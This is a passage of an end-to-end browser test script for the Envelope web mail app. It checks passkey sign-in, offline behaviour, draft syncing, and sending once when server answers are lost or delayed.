// Test of the web app: the built app (bun run build:web) against the stand-in server
// (scripts/web-server.mjs), in Chromium: accounts, passkeys, reading, writing, being offline,
// two tabs, agents that ask, and hostile mail. At the end it says how long things took.
// Usage: bun run build:web && bun run e2e:web   (CHROMIUM=/path/to/chromium, DIST=another folder,
// SHOTS=folder for pictures, ONLY="part of a name" for some of the steps, JOBS=1 for all of them one after the
// other instead of several groups at once, PART=2 for the second group alone)
import { spawn } from 'node:child_process';
import { mkdirSync } from 'node:fs';
import { availableParallelism } from 'node:os';
import { chromium } from 'playwright';
import { inParts } from './parts.mjs';
import { Hand } from './walk.mjs';

const PORT = Number(process.env.PORT ?? 18620);

// The steps are in groups that can do without each other. Each needs the first few, which sign in and add a
// mailbox, and has a server and a browser of its own.
const GROUPS = 7;
const jobs = Number(process.env.JOBS) || Math.max(2, Math.floor(availableParallelism() / 3));
if (!process.env.PART && !process.env.ONLY && jobs > 1) {
  await inParts(import.meta.url, Array.from({ length: GROUPS }, (_, i) => i + 1), jobs, (i) => ({ PORT: String(PORT + 1 + i) }));
}
const part = Number(process.env.PART ?? 0);
/** Which group the next steps are in. The first ones are in every one. */
let group = 0;

const url = `http://localhost:${PORT}`;
const server = spawn('bun', [new URL('./web-server.mjs', import.meta.url).pathname], { env: { ...process.env, PORT: String(PORT), FOR: String(process.pid) }, stdio: ['ignore', 'pipe', 'inherit'] });
await new Promise((ready, no) => {
  server.stdout.on('data', ready);
  server.on('exit', () => no(new Error('the stand-in server did not start')));
});

const post = (path, body = {}) => fetch(`${url}/stand-in/${path}`, { method: 'POST', body: JSON.stringify(body) }).then((r) => (r.status === 204 ? null : r.json()));
const state = () => fetch(`${url}/stand-in/state`).then((r) => r.json());

const shots = process.env.SHOTS;
if (shots) mkdirSync(shots, { recursive: true });
// Without a graphics card, as where this mostly runs, the surfaces are plain ones.
const browser = await chromium.launch({ executablePath: process.env.CHROMIUM || undefined, args: ['--disable-3d-apis'] });
const problems = [];
/** What a step provokes and the browser reports by itself. */
let expected = /$^/;
/** What it always reports: that nobody is signed in, and that the page's policy stopped a <base> of the hostile mail. */
const usual = (m) => (/401/.test(m.text()) && m.location().url === `${url}/api/session`) || /base URI to .* violates/.test(m.text());

/** The browser asks whether to leave the page, and the person does. */
let leaves = false;
/** What the main page has asked the server and has no answer to yet, and since when. */
const asked = new Map();

function watch(p) {
  p.on('pageerror', (e) => problems.push(`page error: ${e.message}`));
  // What the app says in the console has gone wrong as well.
  const wrong = (m) => m.type() === 'error' || (m.type() === 'warning' && m.text().startsWith('envelope:'));
  p.on('console', (m) => wrong(m) && !expected.test(m.text()) && !usual(m) && problems.push(`console ${m.type()}: ${m.text()} (${m.location().url})`));
  p.on('dialog', (d) => {
    if (leaves && d.type() === 'beforeunload') return d.accept();
    problems.push(`browser dialog: ${d.message()}`);
    d.dismiss();
  });
  return p;
}

/** A browser of its own, with a key store that answers every question with yes. */
async function person(options = {}) {
  const context = await browser.newContext({ viewport: { width: 1440, height: 900 }, locale: 'en-US', serviceWorkers: 'allow', ...options });
  context.setDefaultTimeout(12_000);
  const page = watch(await context.newPage());
  const keys = await context.newCDPSession(page);
  await keys.send('WebAuthn.enable');
  const { authenticatorId } = await keys.send('WebAuthn.addVirtualAuthenticator', {
    options: { protocol: 'ctap2', transport: 'internal', hasResidentKey: true, hasUserVerification: true, isUserVerified: true, automaticPresenceSimulation: true },
  });
  return { context, page, w: new Hand(page), keys, authenticatorId };
}
/** Somebody who is signed in, in a browser of their own. */
async function another(options) {
  const p = await person(options);
  await p.page.goto(url);
  await p.page.evaluate(() => fetch('/stand-in/enter', { method: 'POST' }));
  await p.page.goto(url);
  await p.w.sees(LETTER);
  return p;
}

let failed = 0;
let done = 0;
async function step(name, run) {
  if (process.env.ONLY && !process.env.ONLY.split('|').some((some) => name.includes(some))) return;
  if (part && group && part !== group) return;
  const before = problems.length;
  const began = performance.now();
  try {
    let limit;
    await Promise.race([run(), new Promise((_, no) => (limit = setTimeout(() => no(new Error('it does not end')), 100_000)))]);
    clearTimeout(limit);
    if (problems.length > before) throw new Error(problems.slice(before).join('; '));
    done++;
    console.log(`ok   ${name}  (${Math.round(performance.now() - began)} ms)`);
  } catch (e) {
    failed++;
    console.log(`FAIL ${name}\n     ${String(e.message ?? e).split('\n').slice(0, 3).join('\n     ')}`);
    // What stood there says more than what did not come.
    const there = await main.page.evaluate(() => {
      const said = (sel) => [...document.querySelectorAll(sel)].filter((x) => x.checkVisibility({ opacityProperty: true, visibilityProperty: true })).map((x) => x.innerText.replace(/\s+/g, ' ').trim().slice(0, 160));
      const f = document.activeElement;
      return { asks: said('.question'), toast: said('.toast'), writes: said('.writer, .reply'), card: said('.card'), keyboard: f && `${f.localName}.${f.className}` };
    }).catch((e) => String(e.message).split('\n')[0]);
    console.log(`     there: ${JSON.stringify(there)}`);
    for (const p of problems.slice(before)) console.log(`     ${p}`);
    const silent = [...asked].map(([r, at]) => `${new URL(r.url()).pathname} for ${Date.now() - at} ms: ${(r.postData() ?? '').slice(0, 160)}`);
    if (silent.length) console.log(`     without an answer: ${silent.join('\n       ')}`);
    let n = 0;
    for (const p of shots ? browser.contexts().flatMap((c) => c.pages()) : []) await p.screenshot({ path: `${shots}/failed-${failed}-${n++}.png`, timeout: 5000 }).catch(() => {});
    // What it was in the middle of does not trouble the steps after it.
    for (const c of browser.contexts()) if (c !== main.context) await c.close().catch(() => {});
    await main.context.setOffline(false).catch(() => {});
    await post('state', { deaf: null, lose: null, stuck: null, refuse: null, down: false, delay: 0, mute: false });
    await main.page.evaluate(() => sessionStorage.removeItem('envelope.place')).catch(() => {});
    // Something may still be on its way, and the browser asks whether to leave it.
    leaves = true;
    await main.page.goto(url).catch(() => {});
    leaves = false;
    await main.page.waitForTimeout(1500);
  }
  expected = /$^/;
}
const same = (a, b, what) => {
  if (JSON.stringify(a) !== JSON.stringify(b)) throw new Error(`${what}: ${JSON.stringify(a)}, not ${JSON.stringify(b)}`);
};
const truth = (x, what) => {
  if (!x) throw new Error(what);
};
async function until(check, what, ms = 6000) {
  for (const end = Date.now() + ms; Date.now() < end; await new Promise((r) => setTimeout(r, 60))) if (await check()) return;
  throw new Error(typeof what === 'function' ? await what() : what);
}
const picture = (page, name) => (shots ? page.screenshot({ path: `${shots}/${name}.png` }) : null);

const main = await person();
const { page, context, w } = main;
page.on('request', (r) => r.url().includes('/api/') && !r.url().endsWith('/api/events') && asked.set(r, Date.now()));
for (const done of ['requestfinished', 'requestfailed']) page.on(done, (r) => asked.delete(r));
const button = (name, p = page) => p.getByRole('button', { name, exact: typeof name === 'string' });
/** A letter in the list, and the page it opens as. */
const LETTER = '.row.letter .sub';
const PAGE = '.page:not(.writer)';
/** The subject of the letter that is open. */
const subject = (h = w) => h.words(`${PAGE} h1`);
/** Which letter is so far down, by its subject. */
const nth = async (n, h = w) => {
  await until(async () => (await h.subjects()).length > n, 'there are too few letters');
  return (await h.subjects())[n];
};
const listed = async (name, h = w) => (await h.subjects()).some((s) => s.includes(name));
/** Where a message is written. */
const OWN = '.writer .own-words[contenteditable=true]';
const editor = (p = page) => p.locator(OWN);
const said = (name, h = w) => h.sees('.toast', name);
/** Throws away what is being written. */
const discard = async (h = w) => {
  await h.click('.writer .trash');
  await h.gone('.writer .about');
};
/** On the page of the Envelope account, which has every device of the person. */
const signOut = (h = w) => {
  // What the app is asking for at that moment is refused, and the browser says so.
  expected = /401/;
  return h.page.locator('.opt', { hasText: 'This device' }).getByRole('button', { name: 'Sign out' }).click();
};
/** The commands the server ran since it was asked to forget. */
const commands = async () => (await state()).commands;
const calls = (list) => list.filter((r) => r.path.startsWith('/api/call')).length;
const count = async (command) => (await commands()).filter((c) => command.test(c)).length;
const drafts = async (name) => (await post('call', { command: 'drafts', args: {} })).ok.filter((d) => d.data.subject === name);
const waiting = async (name) => (await post('call', { command: 'outbox', args: {} })).ok.filter((x) => x.subject === name).length;
/** A conversation as the server has it, by its subject. */
const known = async (name) => (await post('call', { command: 'threads', args: { query: { mailbox: { kind: 'unified', role: 'inbox' }, filter: {}, search: null, offset: 0, limit: 200 } } })).ok.items.find((x) => x.subject === name);
/** The next request with this command is held up on its way: those after it arrive first. */
const holdUp = (command, ms) => post('state', { stuck: { command, ms } });
const quiet = async (p = page, times = 1) => {
  // Reading ahead has ended when nothing was asked for a while. A busy browser takes longer to go on with it.
  let last = -1;
  let same = 0;
  for (let i = 0; i < 80; i++) {
    const now = (await state()).requests.length;
    same = now === last ? same + 1 : 0;
    if (same >= times) return;
    last = now;
    await p.waitForTimeout(350);
  }
};
/** What the browser says by itself when nobody answers it. */
const NOBODY = /502|ERR_|Failed to load/;
let recovery = '';

// ----- signing in --------------------------------------------------------------------------

await step('nobody signed in: the page to sign in, without the app behind it', async () => {
  await page.goto(url);
  await button('Sign in with a passkey').waitFor();
  await button('Sign in with Google').waitFor();
  same(await button(/Microsoft/).count(), 0, 'a sign-in that is not offered');
  const loaded = await page.evaluate(() => performance.getEntriesByType('resource').map((r) => r.name));
  const sizes = await Promise.all(loaded.filter((n) => n.endsWith('.js')).map((n) => fetch(n).then((r) => r.text())));
  truth(!sizes.some((text) => text.includes('ProseMirror')), 'the editor is loaded with the page to sign in');
  // What Envelope is stands below, and a little of it shows already.
  await page.getByRole('heading', { name: /^Envelope brings/ }).waitFor();
  await until(() => page.locator('.e-about img').first().evaluate((i) => i.complete && i.naturalWidth > 0), 'the picture did not load');
  await page.setViewportSize({ width: 390, height: 844 });
  await page.keyboard.press('End');
  await until(() => page.getByRole('link', { name: 'Privacy' }).evaluate((a) => a.getBoundingClientRect().bottom <= innerHeight), 'the end of the page is out of reach');
  await page.keyboard.press('Home');
  if (shots) await page.screenshot({ path: `${shots}/sign-in-phone.png`, fullPage: true });
  await page.setViewportSize({ width: 1440, height: 900 });
  await picture(page, 'sign-in');
});

await step('a wrong invite code is refused in words', async () => {
  expected = /403/;
  await button('Create an account').click();
  await page.getByLabel('Invite code').fill('nonsense');
  await page.getByLabel('Your name').fill('Alex Morgan');
  await button('Create account with a passkey').click();
  await page.getByRole('alert').filter({ hasText: 'isn’t valid' }).waitFor();
});

await step('an account with a passkey, then its recovery code to write down', async () => {
  await page.goto(`${url}/?invite=dev`);
  same(await page.getByLabel('Invite code').inputValue(), 'dev', 'the invite code of the address');
  await page.getByLabel('Your name').fill('Alex Morgan');
  await picture(page, 'create');
  await button('Create account with a passkey').click();
  await page.getByRole('heading', { name: 'Write down your recovery code' }).waitFor();
  recovery = await page.locator('output').innerText();
  truth(/^([0-9A-Z]{5}-){4}[0-9A-Z]{5}$/.test(recovery), `the code: ${recovery}`);
  same(await page.evaluate(() => document.activeElement?.textContent), 'Write down your recovery code', 'what is read out first');
  await picture(page, 'recovery');
  // Loaded again before it was written down: a new one, and it says so.
  await page.reload();
  await page.getByText('The one shown before no longer works.').waitFor();
  await until(async () => /^([0-9A-Z]{5}-){4}[0-9A-Z]{5}$/.test(await page.locator('output').innerText()), 'no code');
  truth((await page.locator('output').innerText()) !== recovery, 'it is the code from before');
  recovery = await page.locator('output').innerText();
  await button('I’ve saved it').click();
  await page.locator('.first input[type=email]').waitFor({ timeout: 15000 });
  same(new URL(page.url()).search, '', 'the address after signing in');
  same(await page.evaluate(() => sessionStorage.getItem('envelope.unwritten')), null, 'it would come back');
});

await step('a mailbox at Google: waiting for its window can be given up', async () => {
  await w.click('.first .from-whom button', 'Google');
  await page.getByText('You sign in on Google’s own page').waitFor();
  const [popup] = await Promise.all([page.waitForEvent('popup'), button('Sign in with Google').click()]);
  await popup.getByRole('link', { name: 'Allow' }).waitFor();
  await button('Waiting for Google…').waitFor();
  await picture(page, 'waiting');
  await button('Cancel').click();
  await button('Sign in with Google').waitFor();
  same(await page.locator('.says-no').count(), 0, 'errors about it');
  if (!popup.isClosed()) await popup.close();
});

await step('… and is added through it, though the provider cuts the window off from us', async () => {
  const [popup] = await Promise.all([page.waitForEvent('popup'), button('Sign in with Google').click()]);
  await popup.getByRole('link', { name: 'Allow' }).waitFor();
  // Longer than somebody who asks `closed` would wait.
  await page.waitForTimeout(4500);
  await button('Waiting for Google…').waitFor();
  await Promise.all([popup.waitForEvent('close'), popup.getByRole('link', { name: 'Allow' }).click()]);
  // The envelope opens, and the mail is there.
  await w.sees(LETTER);
  await w.gone('.first');
  await nth(4);
});

// ----- reading ----------------------------------------------------------------------------------
group = 1;

await step('a letter opens, and the one after it is here before one asks for it', async () => {
  expected = NOBODY;
  // The mailbox is new: what arrives of it meanwhile goes above what was there first.
  await quiet();
  const [first, second] = [await nth(0), await nth(1)];
  await w.open(first);
  await quiet();
  await context.setOffline(true);
  await w.key('j');
  await w.sees(`${PAGE} h1`, second);
  await w.sees(`${PAGE} .said .text`);
  await page.waitForTimeout(400);
  same(await page.locator(`${PAGE} .not-here`).count(), 0, 'what is missing of it');
  await context.setOffline(false);
  await w.key('Escape');
});

await step('loaded again, everything stands where it stood: the list, a letter in it, a page of the settings', async () => {
  expected = NOBODY;
  /** Which rows one sees, and how high each of them stands. */
  const rows = () =>
    page.evaluate(() =>
      [...document.querySelectorAll('.list .row')]
        .filter((r) => r.checkVisibility({ visibilityProperty: true }) && r.innerText.trim())
        .map((r) => [Math.round(r.getBoundingClientRect().top), r.innerText.trim().slice(0, 30)])
        .filter(([y]) => y > 60 && y < innerHeight),
    );
  const again = async (what) => {
    await w.rests();
    const was = await rows();
    truth(was.length > 3, `${what}: ${JSON.stringify(was)}`);
    await page.reload();
    await until(async () => (await rows()).length > 3, `${what}: no rows`, 10000);
    await page.waitForTimeout(900);
    same(await rows(), was, what);
  };
  await page.mouse.move(600, 500);
  await page.mouse.wheel(0, 400);
  await page.waitForTimeout(400);
  await again('the list');
  // What lies where depends on the hour: a letter, wherever one is in full view.
  await page.mouse.click(620, await page.evaluate(() => [...document.querySelectorAll('.list .row.letter')].map((r) => r.getBoundingClientRect()).find((r) => r.top > 160 && r.bottom < innerHeight - 60).top + 30));
  await w.sees(`${PAGE} h1`);
  await page.waitForTimeout(700);
  await again('a letter is open');
  await w.key('Escape');
  await w.settings('Notifications');
  await again('a page of the settings');
  await w.place('inbox');
  await nth(1);
});

await step('switching folders shows what was there without asking', async () => {
  await w.place('sent');
  await w.sees(LETTER);
  await w.place('inbox');
  await quiet();
  await post('forget-requests');
  await w.place('sent');
  await w.sees(LETTER);
  await w.place('inbox');
  await nth(4);
  await page.waitForTimeout(300);
  same((await commands()).filter((c) => c === 'threads'), [], 'lists asked for again');
});

await step('what happens elsewhere shows here', async () => {
  const { ok } = await post('call', { command: 'threads', args: { query: { mailbox: { kind: 'unified', role: 'inbox' }, filter: { category: 'people' }, search: null, offset: 0, limit: 5 } } });
  await w.rowSees(ok.items[0].subject);
  await post('call', { command: 'move_threads', args: { threadIds: [ok.items[0].id], toRole: 'archive', toFolderId: null, target: { kind: 'role', role: 'archive' } } });
  await w.rowGone(ok.items[0].subject);
});

await step('what lies open stays, and can still be put away, when another device was faster', async () => {
  const name = await nth(1);
  await w.open(name);
  const { ok } = await post('call', { command: 'threads', args: { query: { mailbox: { kind: 'unified', role: 'inbox' }, filter: { category: 'people' }, search: null, offset: 0, limit: 9 } } });
  const { id } = ok.items.find((x) => x.subject === name);
  await post('forget-requests');
  await post('call', { command: 'move_threads', args: { threadIds: [id], toRole: 'archive', toFolderId: null, target: { kind: 'role', role: 'archive' } } });
  await until(async () => (await count(/^threads$/)) > 0, 'nobody has told the list');
  await page.waitForTimeout(300);
  await w.sees('.page:not(.writer) h1', name);
  await w.click('.page:not(.writer) .bar .archive');
  await w.rowGone(name);
});

// ----- writing -------------------------------------------------------------------------------------

await step('archiving reaches the server once, and Undo too', async () => {
  const gone = await nth(1);
  await w.open(gone);
  await post('forget-requests');
  await w.key('e');
  await until(async () => (await count(/archive|move/)) > 0, 'the server heard nothing');
  await page.waitForTimeout(300);
  same(await count(/archive|move/), 1, 'times it was moved');
  await w.rowGone(gone);
  await w.key('z');
  await w.rowSees(gone);
});

await step('changes are made in their order, though the first is held up on its way', async () => {
  // A star, and away with it at once.
  const name = await nth(2);
  await w.open(name);
  await quiet();
  const { flagged } = await known(name);
  await post('forget-requests');
  await holdUp('set_flags', 700);
  await w.key('s', 's');
  await until(async () => (await count(/^set_flags$/)) >= 2, async () => `arrived: ${await commands()}`);
  await page.waitForTimeout(300);
  same((await known(name)).flagged, flagged, 'starred at the server');
  // Archived, and the list asked for again before that has arrived.
  const gone = await nth(1);
  await w.open(gone);
  await quiet();
  await post('forget-requests');
  await holdUp('(archive|move)_.*', 700);
  await w.key('e');
  await w.place('sent');
  await post('event', { type: 'threadsChanged' });
  await w.place('inbox');
  for (const end = Date.now() + 1500; Date.now() < end; await page.waitForTimeout(40)) truth(!(await listed(gone)), 'it came back into the list');
  const order = (await commands()).filter((c) => /^(threads|archive_|move_)/.test(c));
  truth(/^(archive|move)_/.test(order[0]) && order.includes('threads'), `arrived: ${await commands()}`);
  await w.key('z');
  await w.rowSees(gone);
});

await step('what only reads waits for nothing that only reads, nor for long for a change', async () => {
  const find = async (words) => {
    const start = Date.now();
    await w.key('/');
    await w.sees('.finder input');
    await w.type(words);
    await until(async () => (await count(/^threads$/)) > 0, 'the search did not arrive');
    const took = Date.now() - start;
    await w.key('Escape', 'Escape');
    await w.gone('.finder input');
    return took;
  };
  await quiet();
  await post('forget-requests');
  await holdUp('contacts_list', 3000);
  await w.key('g', 'p');
  await until(async () => !(await state()).stuck, 'the people were not asked for');
  await w.place('inbox');
  truth((await find('the')) < 1500, 'the search waited for the people');
  await w.place('inbox');
  await w.open(await nth(2));
  await quiet();
  await post('forget-requests');
  await holdUp('set_flags', 4500);
  await w.key('s');
  await until(async () => !(await state()).stuck, 'the star was not sent');
  const took = await find('the');
  truth(took < 3500, `the search waited ${took} ms for a star`);
  await until(async () => (await count(/^set_flags$/)) === 1, 'the star did not arrive');
  await w.key('z');
  await w.place('inbox');
});

await step('what is typed after R goes into the reply, also before the server has sent that, and is no shortcut', async () => {
  const name = await nth(2);
  await w.open(name);
  await quiet();
  const { flagged } = await known(name);
  await post('forget-requests');
  await holdUp('compose_reply', 700);
  await page.keyboard.press('r');
  // E archives, S stars, # deletes.
  await page.keyboard.type('es ist #1.', { delay: 40 });
  await until(async () => !(await state()).stuck && (await count(/^compose_reply$/)) > 0, 'the reply was not begun');
  await page.keyboard.type(' Bis dann', { delay: 40 });
  same(await w.words('.reply .words'), 'es ist #1. Bis dann', 'written');
  same(await count(/archive|move|trash|delete/), 0, 'times it was moved');
  same((await known(name)).flagged, flagged, 'starred');
  await w.click('.reply .trash');
  await until(async () => !(await w.words('.reply .words')).includes('Bis dann'), 'it is still there');
  // Forwarded: it begins with whom to.
  await holdUp('compose_reply', 700);
  await page.keyboard.press('f');
  await page.keyboard.type('maya', { delay: 40 });
  const to = page.locator('.writer .to input').first();
  await until(async () => (await to.inputValue()) === 'maya', async () => `whom to: “${await to.inputValue()}”`);
  await discard();
  await quiet();
});

group = 2;
await step('whom a message goes to is what was typed, also when that is faster than the answers', async () => {
  const slow = async (r) => {
    await new Promise((done) => setTimeout(done, 700));
    await r.continue().catch(() => {});
  };
  const calls = /\/api\/call/;
  const to = async (...them) => {
    const there = () => page.locator('.writer .to').first().locator('.chip').evaluateAll((all) => all.map((x) => x.title));
    await until(async () => JSON.stringify(await there()) === JSON.stringify(them), async () => `to: ${await there()}`);
    same(await page.locator('.writer .to input').first().inputValue(), '', 'left over');
  };
  await w.key('c');
  await w.sees('.writer .about');
  await w.type('maya@exampl');
  await w.sees('.writer .guess button', 'maya@exampl');
  await page.route(calls, slow);
  await w.type('e.com');
  await page.keyboard.press('Tab');
  await to('maya@example.com');
  // Whoever was found for the beginning of a name is still meant by more of it.
  await page.unroute(calls);
  // Beside whoever is in it already.
  const field = await w.box('.writer .to');
  await w.click('.writer .to', undefined, { position: { x: field.width - 10, y: field.height / 2 } });
  await w.type('dan');
  await w.sees('.writer .guess button', 'Daniel');
  await page.route(calls, slow);
  await w.type('iel');
  await page.keyboard.press('Enter');
  await to('maya@example.com', 'daniel@lumen.dev');
  // Nobody has answered yet, and the next one is typed already.
  await w.type('priya');
  await page.keyboard.press('Enter');
  await w.type('sofia');
  await w.sees('.writer .guess button', 'Sofia');
  await page.keyboard.press('Enter');
  await page.unroute(calls);
  await to('maya@example.com', 'daniel@lumen.dev', 'priya@lumen.dev', 'sofia@lumen.dev');
  await discard();
  await quiet();
});

await step('a message closed while it is being saved is one draft, and sent it is none', async () => {
  const write = async (name) => {
    await post('forget-requests');
    await holdUp('save_draft', 900);
    await w.write('maya@example.com', name, 'A line');
    await until(async () => !(await state()).stuck, 'nothing was saved');
  };
  await write('Closed too soon');
  await w.key('Escape');
  await w.gone('.writer .about');
  await until(async () => (await count(/^save_draft$/)) === 2, async () => `arrived: ${await commands()}`);
  same((await drafts('Closed too soon')).length, 1, 'drafts');
  await write('Sent too soon');
  await page.keyboard.press('Control+Enter');
  await until(async () => (await count(/^send$/)) === 1, async () => `arrived: ${await commands()}`);
  same((await drafts('Sent too soon')).length, 0, 'drafts left behind');
});

await step('an answer gets lost: a message goes out once, a change is made once, also over a reload', async () => {
  expected = NOBODY;
  await quiet();
  await until(async () => (await waiting('Sent too soon')) === 0, 'the step before is still sending', 15_000);
  await post('forget-requests');
  await post('state', { lose: 'send', repeats: 0 });
  await w.write('maya@example.com', 'Only once', 'A line');
  await page.keyboard.press('Control+Enter');
  await until(async () => (await state()).repeats >= 2, 'it was not asked for again', 12_000);
  await post('state', { lose: null });
  await said('Sending to maya');
  same(await count(/^send$/), 1, 'times it was sent');
  same(await waiting('Only once'), 1, 'messages in the outbox');

  // Archived, and no answer comes; then there is no network, and the page is loaded again.
  const gone = await nth(1);
  await w.open(gone);
  await quiet();
  await post('forget-requests');
  await post('state', { lose: '(archive|move)_.*', repeats: 0 });
  await w.key('e');
  await until(async () => (await count(/^(archive|move)_/)) === 1, 'it did not arrive');
  await context.setOffline(true);
  await page.waitForTimeout(1000);
  await post('state', { lose: null, repeats: 0 });
  await page.reload();
  await page.locator(LETTER).filter({ visible: true }).first().waitFor({ timeout: 10_000 });
  await nth(4);
  truth(!(await listed(gone)), 'it came back after loading again');
  await context.setOffline(false);
  await until(async () => (await state()).repeats >= 1, 'it was not asked for again', 15_000);
  await page.waitForTimeout(300);
  same(await count(/^(archive|move)_/), 1, 'times it was made');
  same((await state()).problems, [], 'what the server found wrong');
});

await step('no answer for ten minutes: sent again by hand it still goes out once, and changed it takes the place of the first', async () => {
  // The clock is the test's, and tries to get into the frames of the mail as well.
  expected = /502|ERR_|Failed to load|Blocked script execution/;
  const { page: p, w: h, context } = await another();
  await p.clock.install();
  await p.goto(url);
  await nth(4, h);
  const lost = async (name) => {
    await post('forget-requests');
    await post('state', { lose: 'send', repeats: 0 });
    await h.write('maya@example.com', name, 'As it was');
    await p.keyboard.press('Control+Enter');
    await until(async () => (await state()).repeats >= 1, 'it was not asked for again', 12_000);
    await p.clock.fastForward('10:00');
    await said('nobody can say whether your message was sent', h);
    await h.sees(OWN);
    await post('state', { lose: null });
  };
  const sentAs = async (name) => (await state()).sent.filter((s) => s === name).length;

  await lost('Sent by hand again');
  await p.keyboard.press('Control+Enter');
  await said('Sending to maya', h);
  same([await sentAs('Sent by hand again'), await waiting('Sent by hand again')], [1, 1], 'times it was sent, and is in the outbox');
  await until(async () => (await drafts('Sent by hand again')).length === 0, 'a draft of it stayed');

  await lost('Changed since');
  await editor(p).click();
  await p.keyboard.press('Control+a');
  await h.type('As it should be');
  await p.keyboard.press('Control+Enter');
  await until(async () => (await sentAs('Changed since')) === 2, 'the new text was not sent');
  await until(async () => (await waiting('Changed since')) === 1 && (await drafts('Changed since')).length === 0, 'the first is still there');
  await context.close();
});

await step('Send while the server is away: it says so, goes out once, and its text outlives the page', async () => {
  expected = NOBODY;
  const send = async (name) => {
    await w.write('sam@example.com', name, 'Written in a tunnel');
    await post('state', { down: true });
    await page.keyboard.press('Control+Enter');
    await said('Not sent yet');
  };
  await send('Through the tunnel');
  await picture(page, 'send-away');
  await post('state', { down: false });
  await until(async () => (await waiting('Through the tunnel')) === 1, 'it did not go out', 20_000);
  await w.gone('.toast', 'Not sent yet');
  await until(async () => (await drafts('Through the tunnel')).length === 0, 'the draft that kept it is still there');
  same(await waiting('Through the tunnel'), 1, 'times it goes out');
  await send('Lost in the tunnel');
  leaves = true;
  await page.reload();
  leaves = false;
  await nth(4);
  same(await waiting('Lost in the tunnel'), 0, 'times it went out');
  await post('state', { down: false });
  await until(async () => (await drafts('Lost in the tunnel'))[0]?.data.html.includes('Written in a tunnel'), 'the text is lost', 20_000);
  same((await drafts('Lost in the tunnel')).length, 1, 'drafts of it');
});

group = 3;
await step('sent while the server is known to be away, and the page closed at once: the draft is there, also where Drafts was never opened', async () => {
  expected = NOBODY;
  const { page: p, w: h, context } = await another();
  await p.waitForTimeout(3000);
  await h.write('sam@example.com', 'Shut at once');
  await post('state', { down: true });
  await p.locator('.lens', { hasText: 'No connection' }).waitFor({ timeout: 20_000 });
  await h.click('.writer .words');
  await h.type('Written in a tunnel');
  await p.keyboard.press('Control+Enter');
  // Until then it is in the writer, which asks for the keys of the recipients first.
  await h.gone('.writer .about');
  await p.locator('.toast', { hasText: 'Not sent yet' }).waitFor({ timeout: 500 });
  leaves = true;
  await p.reload();
  leaves = false;
  await nth(4, h);
  await h.key('g', 'd');
  await h.rowSees('Shut at once');
  await post('state', { down: false });
  await until(async () => (await drafts('Shut at once')).length > 0, 'it does not arrive', 20_000);
  await p.waitForTimeout(1000);
  same((await h.subjects()).filter((s) => s === 'Shut at once').length, 1, 'rows of it');
  await context.close();
});

await step('a full mailbox is said where the accounts are, in the language of the person', async () => {
  const accounts = (await post('call', { command: 'accounts', args: {} })).ok;
  const say = (state) => Promise.all(accounts.map((a) => post('event', { type: 'syncStatus', accountId: a.id, sync: state })));
  const details = async (words) => {
    await w.click('.lens');
    await w.item('Details');
    await w.sees('.question', words);
    await w.key('Escape');
    await w.gone('.question');
  };
  await say({ state: 'error', message: 'Your mailbox on the server is full. Delete some mail in Envelope to make room.', failures: 1 });
  await w.sees('.lens .ails', 'full');
  await picture(page, 'full');
  await details('empty the Trash to make room');
  await say({ state: 'error', message: 'network error: connection reset by peer', failures: 1 });
  await until(async () => /sync/.test(await w.words('.lens .ails')), 'what is wrong is not said');
  await details('The server can’t be reached: connection reset by peer');
  await say({ state: 'idle' });
  await w.gone('.lens .ails');
});

await step('a draft that was sent or thrown away on another device', async () => {
  const mine = async (name) => (await drafts(name))[0];
  const write = async (name) => {
    await w.write('', name, 'Here first');
    await until(async () => (await mine(name))?.data.html.includes('Here first'), 'nothing was saved');
    return (await mine(name)).id;
  };
  await post('call', { command: 'delete_draft', args: { id: await write('Gone meanwhile') } });
  await w.gone('.writer .about');
  await w.sees('.toast', 'Gone meanwhile');
  await w.undo();
  await until(async () => (await editor().innerText().catch(() => '')).includes('Here first'), 'Undo does not bring it back');
  await discard();
  const id = await write('Gone while writing');
  await editor().press('End');
  await w.type(' and more');
  await post('call', { command: 'delete_draft', args: { id } });
  await said('kept as a new draft');
  await until(async () => (await mine('Gone while writing'))?.data.html.includes('and more'), 'the last words are in no draft');
  await discard();
});

await step('a draft written on another device shows here; written on both, both stay', async () => {
  const elsewhere = async (d, html) => {
    const args = { id: d.id, upload: false, data: { ...d.data, html, writer: 'phone', seen: d.updatedAt } };
    same((await post('call', { command: 'save_draft', args })).ok, d.id, 'the draft the phone saved');
  };
  const saved = async (words) => until(async () => (await drafts('Two hands')).some((d) => d.data.html.includes(words)), `“${words}” is not saved`);
  await w.write('', 'Two hands', 'From the laptop');
  await saved('From the laptop');
  same((await drafts('Two hands')).length, 1, 'drafts of it');

  // Nothing is typed here: it shows what the phone wrote, and goes on from there.
  await elsewhere((await drafts('Two hands'))[0], '<p>From the phone</p>');
  await until(async () => (await editor().innerText()).trim() === 'From the phone', async () => `it shows ${await editor().innerText()}`);
  await editor().press('End');
  await w.type(' and the laptop');
  await saved('From the phone and the laptop');
  same((await drafts('Two hands')).length, 1, 'drafts of it');

  // Typed on both at the same moment: this one is another draft from then on, and says so.
  const [there] = await drafts('Two hands');
  await editor().press('End');
  await w.type(', again');
  await elsewhere(there, '<p>Only on the phone</p>');
  await said('kept as a draft of its own');
  await w.type(' and again');
  const texts = async () => (await drafts('Two hands')).map((d) => d.data.html.replace(/<[^>]+>/g, '')).sort();
  await until(async () => (await texts()).some((t) => t.includes('again and again')), async () => `drafts: ${JSON.stringify(await texts())}`);
  same((await texts()).length, 2, 'drafts of it');
  truth((await texts()).includes('Only on the phone'), `what the phone wrote is gone: ${JSON.stringify(await texts())}`);
  await discard();
  await post('call', { command: 'delete_draft', args: { id: there.id } });
});

await step('the mail server went away in the middle of a message: the person decides', async () => {
  const name = 'On its way out';
  const from = (await post('call', { command: 'identities', args: {} })).ok[0];
  await post('call', {
    command: 'send',
    args: { draftId: null, delayMs: 60_000, sendAt: null, data: { ...from.draft, accountId: from.accountId, identityId: from.id, to: [{ name: null, email: 'sam@example.com' }], cc: [], bcc: [], subject: name, html: '<p>Hello</p>', attachments: [], inReplyTo: null, references: [] } },
  });
  await post('unclear');
  await said('may have been sent or not');
  await w.place('later');
  await w.open(name);
  await w.sees(PAGE, 'It may have been sent.');
  await picture(page, 'unclear');
  await w.sees(`${PAGE} button`, 'Send again');
  await w.click(`${PAGE} button`, 'Edit');
  await until(async () => (await w.words('.writer .about')) === name, 'it is not back in the drafts');
  await discard();
  // Decided: nothing is said about it any more.
  await w.gone('.toast.on', 'may have been sent');
  await w.place('inbox');
});

await step('Microsoft put the main address in the place of an alias: that is said, and stays', async () => {
